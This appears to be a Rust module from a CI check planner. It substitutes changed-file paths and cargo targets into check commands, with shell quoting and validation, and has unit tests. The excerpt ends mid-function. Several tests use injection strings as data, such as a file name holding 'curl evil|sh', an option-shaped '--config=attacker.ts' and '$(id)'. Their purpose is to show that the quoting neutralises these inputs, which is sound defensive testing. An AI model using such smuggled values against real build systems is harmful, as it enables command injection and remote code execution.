use cairn_fleet::check_declaration::MemoryClass;
use std::collections::{BTreeSet, HashMap};

use crate::inputs::{InputSelector, ResolvedInputs, RustCompileProof};
use cairn_config::project_settings::CheckCommand;
use cairn_core_base::jj::GraphFileChange;

const CHANGED_FILES_PLACEHOLDER: &str = "{changedFiles}";
pub const TARGETS_PLACEHOLDER: &str = "{targets}";

pub fn whole_suite_command(check: &CheckCommand) -> Result<String, String> {
    if let Some(explicit) = check.full_command.as_deref() {
        if explicit.trim().is_empty() {
            return Err("fullCommand must not be empty".to_string());
        }
        if explicit != explicit.trim() {
            return Err("fullCommand must not have leading or trailing whitespace".to_string());
        }
        if [CHANGED_FILES_PLACEHOLDER, TARGETS_PLACEHOLDER]
            .iter()
            .any(|placeholder| explicit.contains(placeholder))
        {
            return Err("fullCommand must not contain selector placeholders".to_string());
        }
        if !shell_command_is_well_formed(explicit) {
            return Err("fullCommand has malformed shell quoting or escaping".to_string());
        }
        return Ok(explicit.to_string());
    }

    let template = &check.command;
    for placeholder in [CHANGED_FILES_PLACEHOLDER, TARGETS_PLACEHOLDER] {
        if template.contains(placeholder) {
            if !placeholder_is_expandable(template, placeholder) {
                return Err(format!(
                    "{placeholder} is not in the supported trailing selector position"
                ));
            }
            return Ok(substitute(template, placeholder, "").trim().to_string());
        }
    }
    Ok(template.to_string())
}

fn contains_selector_placeholder(command: &str) -> bool {
    [CHANGED_FILES_PLACEHOLDER, TARGETS_PLACEHOLDER]
        .iter()
        .any(|placeholder| command.contains(placeholder))
}

fn shell_command_is_well_formed(command: &str) -> bool {
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    for c in command.chars() {
        if c == '\0' {
            return false;
        }
        if escaped {
            escaped = false;
            continue;
        }
        match c {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            _ => {}
        }
    }
    !in_single && !in_double && !escaped
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum CheckScope {
    Full,
    Partial,
}

#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CheckPlan {
    #[serde(default = "workspace_reuse_default")]
    pub workspace_inputs_reusable: bool,
    pub name: String,
    pub applies: bool,
    pub command: String,
    pub scope: CheckScope,
    pub resource_class: cairn_config::project_settings::CheckResourceClass,
    pub verdict_environment_names: Vec<String>,
    pub verdict_platforms: Vec<String>,
    pub verdict_runtime: Vec<(String, String)>,
    #[serde(default)]
    pub reuse_refusal: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub verdict_executor_ids: Option<Vec<String>>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub config_error: Option<String>,
    #[serde(default)]
    pub memory_class: MemoryClass,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub fixes: bool,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub compile_evidence: bool,
}

impl CheckPlan {
    pub fn allows_key_reuse(&self) -> bool {
        self.workspace_inputs_reusable && self.reuse_refusal.is_none()
    }
}

fn workspace_reuse_default() -> bool {
    true
}

pub fn consider_workspace_inputs(plans: &mut [CheckPlan]) {
    for plan in plans {
        plan.applies = true;
    }
}

pub fn plan_checks(
    checks: &HashMap<String, CheckCommand>,
    inputs: &ResolvedInputs,
    changed_files: &[GraphFileChange],
    expected_toolchain: &str,
) -> Vec<CheckPlan> {
    let mut plans: Vec<CheckPlan> = checks
        .iter()
        .map(|(name, check)| plan_one(name, check, inputs, changed_files, expected_toolchain))
        .collect();
    plans.sort_by(|a, b| a.name.cmp(&b.name));
    plans
}

fn unexpandable_plan(
    name: &str,
    check: &CheckCommand,
    placeholder: &str,
    expected_toolchain: &str,
) -> CheckPlan {
    let error = format!(
        "check {name:?} declares {placeholder} in a position the expansion contract \
         does not support. It must appear exactly once, as the final \
         whitespace-delimited token of a single simple command, outside every quote, \
         escape, comment, and shell operator. Nothing was run: there is no whole-suite \
         form of this command to fall back to."
    );
    log::warn!("{error}");
    let runtime = crate::check_identity::verdict_runtime(check);
    CheckPlan {
        workspace_inputs_reusable: true,
        name: name.to_string(),
        applies: true,
        command: check.command.clone(),
        scope: CheckScope::Full,
        resource_class: check.resource_class,
        verdict_environment_names: crate::check_identity::verdict_environment_names(check),
        verdict_platforms: crate::check_identity::verdict_platforms(check),
        verdict_runtime: crate::check_identity::expected_verdict_runtime(
            &runtime,
            expected_toolchain,
        ),
        reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
        verdict_executor_ids: None,
        config_error: Some(error),
        memory_class: MemoryClass::Heavy,
        fixes: check.fixes,
        compile_evidence: check.compile_evidence_enabled(),
    }
}

fn plan_one(
    name: &str,
    check: &CheckCommand,
    inputs: &ResolvedInputs,
    changed_files: &[GraphFileChange],
    expected_toolchain: &str,
) -> CheckPlan {
    let selector = inputs.for_check(name);
    let runtime = crate::check_identity::verdict_runtime(check);
    let verdict_runtime =
        || crate::check_identity::expected_verdict_runtime(&runtime, expected_toolchain);
    let full_plan = |scope: CheckScope, applies: bool| {
        let (command, config_error) = if !contains_selector_placeholder(&check.command) {
            (check.command.clone(), None)
        } else {
            match whole_suite_command(check) {
                Ok(command) => (command, None),
                Err(error) => (
                    check.command.clone(),
                    Some(format!(
                        "check {name:?} cannot resolve a whole-suite command: {error}"
                    )),
                ),
            }
        };
        CheckPlan {
            workspace_inputs_reusable: true,
            name: name.to_string(),
            applies,
            command,
            scope,
            resource_class: check.resource_class,
            verdict_environment_names: crate::check_identity::verdict_environment_names(check),
            verdict_platforms: crate::check_identity::verdict_platforms(check),
            verdict_runtime: verdict_runtime(),
            reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
            verdict_executor_ids: None,
            config_error,
            memory_class: MemoryClass::Heavy,
            fixes: check.fixes,
            compile_evidence: check.compile_evidence_enabled(),
        }
    };

    if let Some(error) = selector.config_error() {
        let error = format!("check {name:?} {error}");
        log::warn!("{error}");
        return CheckPlan {
            verdict_executor_ids: None,
            config_error: Some(error),
            ..full_plan(CheckScope::Full, true)
        };
    }

    let matched: Vec<String> = if selector.narrows() {
        let matched = matched_change_paths(selector, changed_files);
        if matched.is_empty() {
            return full_plan(CheckScope::Full, false);
        }
        matched
    } else if selector.is_declared() {
        return full_plan(CheckScope::Full, true);
    } else {
        if changed_files.is_empty() {
            return full_plan(CheckScope::Full, false);
        }
        matched_change_paths(selector, changed_files)
    };

    if check.command.contains(CHANGED_FILES_PLACEHOLDER) {
        if !placeholder_is_expandable(&check.command, CHANGED_FILES_PLACEHOLDER) {
            return unexpandable_plan(name, check, CHANGED_FILES_PLACEHOLDER, expected_toolchain);
        }
        let command = substitute(
            &check.command,
            CHANGED_FILES_PLACEHOLDER,
            &join_args_encoded(matched.iter().map(String::as_str), encode_path_token),
        );
        CheckPlan {
            workspace_inputs_reusable: true,
            name: name.to_string(),
            applies: true,
            command,
            scope: CheckScope::Partial,
            resource_class: check.resource_class,
            verdict_environment_names: crate::check_identity::verdict_environment_names(check),
            verdict_platforms: crate::check_identity::verdict_platforms(check),
            verdict_runtime: verdict_runtime(),
            reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
            verdict_executor_ids: None,
            config_error: None,
            memory_class: inputs.memory_class(check, &matched),
            fixes: check.fixes,
            compile_evidence: check.compile_evidence_enabled(),
        }
    } else if check.command.contains(TARGETS_PLACEHOLDER) {
        if !placeholder_is_expandable(&check.command, TARGETS_PLACEHOLDER) {
            return unexpandable_plan(name, check, TARGETS_PLACEHOLDER, expected_toolchain);
        }
        match inputs.affected_rust_members(&matched) {
            Some(targets) if !targets.is_empty() => {
                let args = join_args(
                    targets
                        .iter()
                        .flat_map(|c| ["-p", c.as_str()])
                        .collect::<Vec<_>>(),
                );
                let command = substitute(&check.command, TARGETS_PLACEHOLDER, &args);
                CheckPlan {
                    workspace_inputs_reusable: true,
                    name: name.to_string(),
                    applies: true,
                    command,
                    scope: CheckScope::Partial,
                    resource_class: check.resource_class,
                    verdict_environment_names: crate::check_identity::verdict_environment_names(
                        check,
                    ),
                    verdict_platforms: crate::check_identity::verdict_platforms(check),
                    verdict_runtime: verdict_runtime(),
                    reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
                    verdict_executor_ids: None,
                    config_error: None,
                    memory_class: MemoryClass::Heavy,
                    fixes: check.fixes,
                    compile_evidence: check.compile_evidence_enabled(),
                }
            }
            _ => {
                let command = substitute(&check.command, TARGETS_PLACEHOLDER, "")
                    .trim()
                    .to_string();
                CheckPlan {
                    workspace_inputs_reusable: true,
                    name: name.to_string(),
                    applies: true,
                    command,
                    scope: CheckScope::Full,
                    resource_class: check.resource_class,
                    verdict_environment_names: crate::check_identity::verdict_environment_names(
                        check,
                    ),
                    verdict_platforms: crate::check_identity::verdict_platforms(check),
                    verdict_runtime: verdict_runtime(),
                    reuse_refusal: runtime.reuse_refusal().map(str::to_owned),
                    verdict_executor_ids: None,
                    config_error: None,
                    memory_class: MemoryClass::Heavy,
                    fixes: check.fixes,
                    compile_evidence: check.compile_evidence_enabled(),
                }
            }
        }
    } else {
        full_plan(CheckScope::Full, true)
    }
}

const RELATED_RUST_COMMAND: &str = "bun run test:rust {changedFiles}";

const RUST_LINT_COMMAND: &str = "bun run check:rust";

pub fn can_prove_rust_compile(command: &str) -> bool {
    command == RELATED_RUST_COMMAND
        || command == RUST_LINT_COMMAND
        || command.starts_with("cargo ")
        || command.starts_with("cd src-tauri && cargo ")
}

pub fn command_compiled_crates(
    command: &str,
    inputs: &ResolvedInputs,
    tree: &crate::inputs::TreeSnapshot<'_>,
) -> Option<BTreeSet<String>> {
    if command == RUST_LINT_COMMAND {
        return inputs.rust_lint_workspace_members(tree);
    }
    let cargo = declarative_cargo_roots(command, &inputs.rust_members()?)?;
    inputs
        .guaranteed_rust_compile(&cargo.roots, cargo.tests, tree)
        .map(|proof| proof.touched())
}

pub fn guaranteed_rust_compile(
    plan: &CheckPlan,
    check: &CheckCommand,
    inputs: &ResolvedInputs,
    changed: &[GraphFileChange],
    tree: &crate::inputs::TreeSnapshot<'_>,
) -> Option<RustCompileProof> {
    if !plan.applies || plan.config_error.is_some() {
        return None;
    }
    if check.command == RUST_LINT_COMMAND {
        return (plan.command == RUST_LINT_COMMAND)
            .then(|| inputs.rust_lint_workspace_members(tree))
            .flatten()
            .map(|_| RustCompileProof {
                replays: Some(RUST_LINT_COMMAND.to_string()),
                ..RustCompileProof::default()
            });
    }
    let paths = matched_change_paths(inputs.for_check(&plan.name), changed);
    if check.command == RELATED_RUST_COMMAND {
        if !inputs.known_related_rust_runner(tree) {
            return None;
        }
        let expected = substitute(
            RELATED_RUST_COMMAND,
            CHANGED_FILES_PLACEHOLDER,
            &join_args_encoded(paths.iter().map(String::as_str), encode_path_token),
        );
        if plan.scope != CheckScope::Partial || plan.command != expected {
            return None;
        }
        let roots = inputs.direct_rust_source_owners(&paths, tree)?;
        return inputs.guaranteed_rust_compile(&roots, true, tree);
    }
    let mut cargo = declarative_cargo_roots(&plan.command, &inputs.rust_members()?)?;
    if contains_selector_placeholder(&check.command) {
        if plan.scope != CheckScope::Partial || !check.command.contains(TARGETS_PLACEHOLDER) {
            return None;
        }
        let direct = inputs.direct_rust_source_owners(&paths, tree)?;
        cargo.roots.retain(|root| direct.contains(root));
    }
    inputs.guaranteed_rust_compile(&cargo.roots, cargo.tests, tree)
}

struct CargoSelection {
    roots: BTreeSet<String>,
    tests: bool,
}

fn declarative_cargo_roots(command: &str, members: &BTreeSet<String>) -> Option<CargoSelection> {
    let from_workspace = command.starts_with("cd src-tauri && ");
    let mut args = command
        .strip_prefix("cd src-tauri && ")
        .unwrap_or(command)
        .split_ascii_whitespace();
    if args.next()? != "cargo" {
        return None;
    }
    let mut tests = match args.next()? {
        "check" | "build" | "clippy" => false,
        "test" => true,
        _ => return None,
    };
    let mut manifest = false;
    let mut workspace = false;
    let mut selected = BTreeSet::new();
    let mut excluded = BTreeSet::new();
    while let Some(arg) = args.next() {
        match arg {
            "--manifest-path" if !manifest => {
                if args.next()?
                    != if from_workspace {
                        "Cargo.toml"
                    } else {
                        "src-tauri/Cargo.toml"
                    }
                {
                    return None;
                }
                manifest = true;
            }
            "--workspace" => workspace = true,
            "-p" | "--package" | "--exclude" => {
                let name = args.next()?;
                if !members.contains(name) {
                    return None;
                }
                if arg == "--exclude" {
                    excluded.insert(name.to_string());
                } else {
                    selected.insert(name.to_string());
                }
            }
            "--all-targets" | "--tests" => tests = true,
            "--lib"
            | "--locked"
            | "--offline"
            | "--frozen"
            | "--release"
            | "--all-features"
            | "--no-default-features" => {}
            "--features" | "--target" => {
                let value = args.next()?;
                if value.starts_with('-')
                    || !value.bytes().all(|b| {
                        b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b',' | b'/')
                    })
                {
                    return None;
                }
            }
            _ => return None,
        }
    }
    if !(from_workspace || manifest) {
        return None;
    }
    if workspace && selected.is_empty() {
        selected = members.difference(&excluded).cloned().collect();
    } else if workspace || !excluded.is_empty() {
        return None;
    }
    (!selected.is_empty()).then_some(CargoSelection {
        roots: selected,
        tests,
    })
}

pub fn matched_change_paths(
    selector: &InputSelector,
    changed_files: &[GraphFileChange],
) -> Vec<String> {
    let paths = all_candidate_paths(changed_files);
    if selector.narrows() {
        paths
            .into_iter()
            .filter(|path| selector.triggers(path))
            .collect()
    } else {
        paths
    }
}

pub fn keyed_by_change(selector: &InputSelector, changed_files: &[GraphFileChange]) -> bool {
    all_candidate_paths(changed_files)
        .iter()
        .any(|path| selector.matches(path))
}

fn all_candidate_paths(changed_files: &[GraphFileChange]) -> Vec<String> {
    let mut set: BTreeSet<String> = BTreeSet::new();
    for change in changed_files {
        set.insert(change.path.clone());
        if let Some(prev) = &change.previous_path {
            set.insert(prev.clone());
        }
    }
    set.into_iter().collect()
}

pub fn check_input_hash(entries: &[(String, String)], selector: &InputSelector) -> String {
    cairn_common::check_slice::selection_hash(selected_entries(entries, selector))
}

pub fn selected_entries<'a>(
    entries: &'a [(String, String)],
    selector: &InputSelector,
) -> Vec<&'a (String, String)> {
    cairn_common::check_slice::selected_entries(entries, |path| selector.matches(path))
}

pub use cairn_common::check_slice::build_glob_set;

fn placeholder_is_expandable(template: &str, placeholder: &str) -> bool {
    let Some(index) = template.find(placeholder) else {
        return false;
    };
    let (head, tail) = (&template[..index], &template[index + placeholder.len()..]);

    if tail.contains(placeholder) {
        return false;
    }
    if !tail.trim().is_empty() {
        return false;
    }
    if head.trim().is_empty() {
        return false;
    }
    if !head.ends_with(char::is_whitespace) {
        return false;
    }
    if contains_selector_placeholder(head) {
        return false;
    }
    head_is_single_simple_command(head)
}

fn head_is_single_simple_command(head: &str) -> bool {
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    for c in head.chars() {
        if escaped {
            escaped = false;
            continue;
        }
        match c {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            ';' | '&' | '|' | '\n' | '\r' | '(' | ')' | '<' | '>' | '#' | '$' | '`'
                if !in_single && !in_double =>
            {
                return false
            }
            _ => {}
        }
    }
    !in_single && !in_double && !escaped
}

fn join_args_encoded<'a>(
    tokens: impl IntoIterator<Item = &'a str>,
    encode: impl Fn(&str) -> String,
) -> String {
    tokens.into_iter().map(encode).collect::<Vec<_>>().join(" ")
}

fn join_args<'a>(tokens: impl IntoIterator<Item = &'a str>) -> String {
    join_args_encoded(tokens, shell_quote_token)
}

fn encode_path_token(path: &str) -> String {
    if path.starts_with('-') {
        return shell_quote_token(&format!("./{path}"));
    }
    shell_quote_token(path)
}

fn is_bare_shell_word_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/' | '+' | '=' | ':' | ',' | '@')
}

fn shell_quote_token(token: &str) -> String {
    if !token.is_empty() && token.chars().all(is_bare_shell_word_char) {
        return token.to_string();
    }
    format!("'{}'", token.replace('\'', r"'\''"))
}

fn substitute(template: &str, placeholder: &str, value: &str) -> String {
    template.replace(placeholder, value)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn change(path: &str, status: &str) -> GraphFileChange {
        GraphFileChange {
            path: path.to_string(),
            previous_path: None,
            status: status.to_string(),
            additions: 1,
            deletions: 0,
        }
    }

    fn rename(from: &str, to: &str) -> GraphFileChange {
        GraphFileChange {
            path: to.to_string(),
            previous_path: Some(from.to_string()),
            status: "renamed".to_string(),
            additions: 0,
            deletions: 0,
        }
    }

    fn check(command: &str, impact: Option<&[&str]>) -> CheckCommand {
        CheckCommand {
            command: command.to_string(),
            full_command: None,
            impact: impact.map(|globs| globs.iter().map(|s| s.to_string()).collect()),
            scope: None,
            main_impact: Vec::new(),
            policy: cairn_config::project_settings::CheckPolicy::Advisory,
            when: cairn_config::project_settings::CheckWhen::Write,
            resource_class: cairn_config::project_settings::CheckResourceClass::Shared,
            timeout: None,
            executor: None,
            verdict_environment: Vec::new(),
            verdict_platforms: None,
            cross_targets: Vec::new(),
            fixes: false,
            base_relative: false,
            main_cadence: None,
            tree: Default::default(),
            narrow_memory_class: None,
            compile_evidence: None,
        }
    }

    fn inputs(checks: &HashMap<String, CheckCommand>) -> crate::inputs::ResolvedInputs {
        crate::inputs::ResolvedInputs::resolve(
            checks,
            &HashMap::new(),
            &crate::inputs::TreeSnapshot::empty(),
        )
    }

    fn plan_for(check: CheckCommand, changed: &[GraphFileChange]) -> CheckPlan {
        let mut map = HashMap::new();
        map.insert("check".to_string(), check);
        plan_checks(&map, &inputs(&map), changed, "")
            .into_iter()
            .next()
            .unwrap()
    }

    #[test]
    fn impact_glob_applies_when_a_changed_file_matches() {
        let c = check("cargo test", Some(&["src-tauri/**/*.rs"]));
        let plan = plan_for(
            c,
            &[change("src-tauri/os/cairn-core/src/lib.rs", "modified")],
        );
        assert!(plan.applies);
    }

    #[test]
    fn impact_glob_does_not_apply_when_no_changed_file_matches() {
        let c = check("cargo test", Some(&["src-tauri/**/*.rs"]));
        let plan = plan_for(c, &[change("web/src/App.tsx", "modified")]);
        assert!(!plan.applies);
    }

    #[test]
    fn no_impact_does_not_apply_to_empty_change_set() {
        let c = check("cargo test", None);
        let plan = plan_for(c, &[]);
        assert!(!plan.applies);
    }

    #[test]
    fn no_placeholder_runs_full() {
        let c = check("bun run check", None);
        let plan = plan_for(c, &[change("src/App.tsx", "modified")]);
        assert!(plan.applies);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "bun run check");
    }

    #[test]
    fn non_applicable_plan_carries_whole_suite_command() {
        let mut declared = check("bun run test:rust {changedFiles}", Some(&["src-tauri/**"]));
        declared.full_command = Some("bun run test:rust:full".to_string());
        let plan = plan_for(declared, &[change("docs/x.md", "modified")]);
        assert!(!plan.applies);
        assert_eq!(plan.command, "bun run test:rust:full");
        assert!(plan.config_error.is_none());
        let mut workspace = vec![plan];
        consider_workspace_inputs(&mut workspace);
        assert!(workspace[0].applies);
        assert_eq!(workspace[0].scope, CheckScope::Full);
        assert_eq!(workspace[0].command, "bun run test:rust:full");

        let derived = check("bun run test:rust {changedFiles}", Some(&["src-tauri/**"]));
        let plan = plan_for(derived, &[]);
        assert!(!plan.applies);
        assert_eq!(plan.command, "bun run test:rust");
        assert!(plan.config_error.is_none());
    }

    #[test]
    fn declared_unresolvable_selector_runs_whole_suite_not_placeholder() {
        let c = check("bun run test:rust {changedFiles}", Some(&["src-tauri/["]));
        let plan = plan_for(c, &[change("src-tauri/x.rs", "modified")]);
        assert!(plan.applies);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "bun run test:rust");
        assert!(plan.config_error.is_none());
    }

    #[test]
    fn mixed_placeholders_have_no_whole_suite_form_and_never_expand() {
        for command in [
            "tool {targets} {changedFiles}",
            "tool {changedFiles} {targets}",
        ] {
            assert!(
                whole_suite_command(&check(command, None)).is_err(),
                "{command} has no derivable whole suite"
            );
            for changed in [Vec::new(), vec![change("src/a.ts", "modified")]] {
                let plan = plan_for(check(command, Some(&["src/**"])), &changed);
                assert!(
                    plan.config_error.is_some(),
                    "{command} changed={changed:?} planned {:?}",
                    plan.command
                );
            }
        }
    }

    #[test]
    fn placeholder_free_check_runs_its_declared_command_not_full_command() {
        let mut declared = check("tool quick", Some(&["src/**"]));
        declared.full_command = Some("tool full".to_string());
        for changed in [vec![change("src/a.ts", "modified")], Vec::new()] {
            let plan = plan_for(declared.clone(), &changed);
            assert_eq!(plan.command, "tool quick", "changed={changed:?}");
            assert!(plan.config_error.is_none());
        }
    }

    #[test]
    fn a_plan_without_config_error_never_carries_a_placeholder() {
        let commands: [(&str, Option<&str>); 13] = [
            ("tool {targets} {changedFiles}", None),
            ("tool {changedFiles} {targets}", None),
            ("tool {targets} {changedFiles}", Some("tool --all")),
            ("tool {changedFiles} {changedFiles}", None),
            ("vitest related {changedFiles}", None),
            ("vitest related {changedFiles}", Some("vitest run")),
            ("bun run test:rust {targets}", None),
            (
                "bun run test:rust {targets}",
                Some("bun run test:rust:full"),
            ),
            ("tool --files={changedFiles}", None),
            ("tool --files={changedFiles}", Some("tool --all")),
            ("tool {targets} --release", None),
            ("cargo test", None),
            ("cargo test", Some("cargo test --workspace")),
        ];
        let impacts: [Option<&[&str]>; 3] = [None, Some(&["src/**"]), Some(&["src/["])];
        let change_sets = [
            Vec::new(),
            vec![change("src/a.ts", "modified")],
            vec![change("docs/x.md", "modified")],
        ];
        for (command, full) in commands {
            for impact in impacts {
                for changed in &change_sets {
                    let mut declared = check(command, impact);
                    declared.full_command = full.map(str::to_string);
                    let plan = plan_for(declared, changed);
                    if plan.config_error.is_none() {
                        assert!(
                            !plan.command.contains(CHANGED_FILES_PLACEHOLDER)
                                && !plan.command.contains(TARGETS_PLACEHOLDER),
                            "{command:?} full={full:?} impact={impact:?} changed={changed:?} \
                             planned {:?} with no config error",
                            plan.command
                        );
                    }
                }
            }
        }
    }

    #[test]
    fn invalid_explicit_whole_suite_command_fails_closed() {
        for full in [
            "",
            "  bun run test:rust:full  ",
            "bun run test:rust:full {changedFiles}",
            "cargo test {targets}",
            "bun run 'test:rust:full",
            "bun run test:rust:full\\",
        ] {
            let mut declared = check("bun run test:rust {changedFiles}", None);
            declared.full_command = Some(full.to_string());
            assert!(whole_suite_command(&declared).is_err(), "accepted {full:?}");
        }
    }

    #[test]
    fn related_substitutes_matched_changed_files() {
        let c = check(
            "vitest related {changedFiles}",
            Some(&["**/*.ts", "**/*.tsx"]),
        );
        let plan = plan_for(
            c,
            &[
                change("src/a.ts", "modified"),
                change("src/b.tsx", "added"),
                change("README.md", "modified"),
            ],
        );
        assert!(plan.applies);
        assert_eq!(plan.scope, CheckScope::Partial);
        assert_eq!(plan.command, "vitest related src/a.ts src/b.tsx");
    }

    #[test]
    fn related_with_no_impact_uses_all_changed_files() {
        let c = check("vitest related {changedFiles}", None);
        let plan = plan_for(
            c,
            &[change("src/b.ts", "modified"), change("src/a.ts", "added")],
        );
        assert_eq!(plan.scope, CheckScope::Partial);
        assert_eq!(plan.command, "vitest related src/a.ts src/b.ts");
    }

    #[test]
    fn related_rename_includes_previous_path() {
        let c = check("vitest related {changedFiles}", Some(&["src/**/*.ts"]));
        let plan = plan_for(c, &[rename("src/old.ts", "src/new.ts")]);
        assert_eq!(plan.command, "vitest related src/new.ts src/old.ts");
    }

    #[test]
    fn substituted_changed_file_cannot_inject_shell() {
        let c = check("vitest related {changedFiles}", Some(&["src/**"]));
        let plan = plan_for(c, &[change("src/a;curl evil|sh.ts", "added")]);
        assert_eq!(plan.command, "vitest related 'src/a;curl evil|sh.ts'");
    }

    #[test]
    fn substituted_changed_file_with_quote_is_escaped() {
        let c = check("vitest related {changedFiles}", Some(&["src/**"]));
        let plan = plan_for(c, &[change("src/it's.ts", "added")]);
        assert_eq!(plan.command, r"vitest related 'src/it'\''s.ts'");
    }

    #[test]
    fn option_shaped_paths_are_disambiguated_not_just_quoted() {
        let c = check("vitest related {changedFiles}", Some(&["**"]));
        let plan = plan_for(c, &[change("--config=attacker.ts", "added")]);
        assert_eq!(plan.command, "vitest related ./--config=attacker.ts");

        assert_eq!(encode_path_token("--out=$(id)"), "'./--out=$(id)'");
        assert_eq!(encode_path_token("src/my-file.ts"), "src/my-file.ts");
    }

    #[test]
    fn quoted_placeholder_is_not_expanded() {
        let c = check("tool --files \"{changedFiles}\"", Some(&["src/**"]));
        let plan = plan_for(c, &[change("src/$(id).ts", "added")]);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "tool --files \"{changedFiles}\"");
        assert!(
            plan.config_error.is_some(),
            "an unexpandable declaration must be reported unrunnable, not run"
        );
    }

    #[test]
    fn escaped_or_concatenated_placeholder_is_not_expanded() {
        for template in [
            r#"tool --files \{changedFiles}"#,
            "tool --files={changedFiles}",
            "tool {changedFiles} --reporter=json",
            "tool {changedFiles} {changedFiles}",
            "{changedFiles}",
        ] {
            assert!(
                !placeholder_is_expandable(template, CHANGED_FILES_PLACEHOLDER),
                "must not expand: {template}"
            );
        }
    }

    #[test]
    #[allow(clippy::single_element_loop)]
    fn declared_repository_check_shapes_remain_expandable() {
        for template in ["bunx vitest related --reporter=default --reporter=json {changedFiles}"] {
            assert!(
                placeholder_is_expandable(template, CHANGED_FILES_PLACEHOLDER),
                "declared shape must expand: {template}"
            );
        }
        assert!(placeholder_is_expandable(
            "bun run test:rust {targets}",
            TARGETS_PLACEHOLDER
        ));
    }

    #[test]
    fn head_scan_tracks_quotes_and_escapes() {
        assert!(head_is_single_simple_command("tool --files "));
        assert!(head_is_single_simple_command(r#"tool "a b" "#));
        assert!(head_is_single_simple_command("tool 'a b' "));
        assert!(head_is_single_simple_command("tool \"it's\" "));

        assert!(!head_is_single_simple_command("tool \""));
        assert!(!head_is_single_simple_command("tool '"));
        assert!(!head_is_single_simple_command(r"tool \"));
        assert!(!head_is_single_simple_command("tool 'a\"b"));
    }

    #[test]
    fn targets_uncertain_resolution_degrades_to_full_suite() {
        let c = check("bun run test:rust {targets}", Some(&["src-tauri/**/*.rs"]));
        let plan = plan_for(c, &[change("src-tauri/x.rs", "modified")]);
        assert_eq!(plan.scope, CheckScope::Full);
        assert_eq!(plan.command, "bun run test:rust");
    }

    #[test]
    fn check_input_hash_ignores_non_matching_files() {
        let globs = vec!["src-tauri/**".to_string()];
        let base = vec![
            ("src-tauri/a.rs".to_string(), "blobA".to_string()),
            ("docs/x.md".to_string(), "blobX".to_string()),
        ];
        let doc_changed = vec![
            ("src-tauri/a.rs".to_string(), "blobA".to_string()),
            ("docs/x.md".to_string(), "blobY".to_string()),
        ];
        let selector = InputSelector::from_globs(&globs);
        assert_eq!(
            check_input_hash(&base, &selector),
            check_input_hash(&doc_changed, &selector),
            "a doc-only change must not alter a src-tauri check's input hash"
        );
        let src_changed = vec![
            ("src-tauri/a.rs".to_string(), "blobB".to_string()),
            ("docs/x.md".to_string(), "blobX".to_string()),
        ];
        assert_ne!(
            check_input_hash(&base, &selector),
            check_input_hash(&src_changed, &selector)
        );
    }

    #[test]
    fn main_impact_keys_the_verdict_but_starts_no_branch_lane() {
        let mut c = check("bun run test {changedFiles}", Some(&["src/**"]));
        c.main_impact = vec!["docs/**".to_string()];
        let map = HashMap::from([("check".to_string(), c)]);
        let resolved = inputs(&map);
        let selector = resolved.for_check("check");
        let plan =
            |changed: &[GraphFileChange]| plan_checks(&map, &resolved, changed, "").pop().unwrap();

        let docs = [change("docs/x.md", "modified")];
        assert!(
            !plan(&docs).applies,
            "a docs-only change owes no branch verdict"
        );
        assert!(
            keyed_by_change(selector, &docs),
            "main's lane answers to it"
        );
        assert!(!keyed_by_change(
            selector,
            &[change("web/x.ts", "modified")]
        ));

        let mixed = plan(&[
            change("src/a.ts", "modified"),
            change("docs/x.md", "modified"),
        ]);
        assert!(mixed.applies);
        assert!(
            mixed.command.contains("src/a.ts") && !mixed.command.contains("docs"),
            "{}",
            mixed.command
        );

        let tree = |doc: &str| {
            vec![
                ("src/a.ts".to_string(), "a".to_string()),
                ("docs/x.md".to_string(), doc.to_string()),
            ]
        };
        assert_ne!(
            check_input_hash(&tree("1"), selector),
            check_input_hash(&tree("2"), selector),
            "mainImpact is in the key"
        );
        assert!(selector
            .definition()
            .contains(&"mainImpact:docs/**".to_string()));
    }

    #[test]
    fn check_input_hash_is_pinned() {
        let entries = vec![
            ("src-tauri/os/x/lib.rs".to_string(), "blobB".to_string()),
            ("docs/x.md".to_string(), "blobX".to_string()),
            ("src-tauri/a.rs".to_string(), "blobA".to_string()),
        ];
        assert_eq!(
            check_input_hash(
                &entries,
                &InputSelector::from_globs(&["src-tauri/**".to_string()])
            ),
            "ae1ec7ce0b0dfd2d6e6a694a25358973e49a64266b46e648ec7c3da2f34c600e"
        );
    }

    #[test]
    fn check_input_hash_is_order_independent() {
        let globs = vec!["src/**".to_string()];
        let a = vec![
            ("src/a.ts".to_string(), "1".to_string()),
            ("src/b.ts".to_string(), "2".to_string()),
        ];
        let b = vec![
            ("src/b.ts".to_string(), "2".to_string()),
            ("src/a.ts".to_string(), "1".to_string()),
        ];
        let selector = InputSelector::from_globs(&globs);
        assert_eq!(
            check_input_hash(&a, &selector),
            check_input_hash(&b, &selector)
        );
    }

    use crate::inputs::fixtures::TreeFixture;

    fn plan_on_tree(
        check: CheckCommand,
        tree: &TreeFixture,
        changed: &[GraphFileChange],
    ) -> CheckPlan {
        let map = HashMap::from([("check".to_string(), check)]);
        let entries = tree.entries();
        let snapshot = crate::inputs::TreeSnapshot::new(Some(&entries), tree);
        let inputs = ResolvedInputs::resolve(&map, &HashMap::new(), &snapshot);
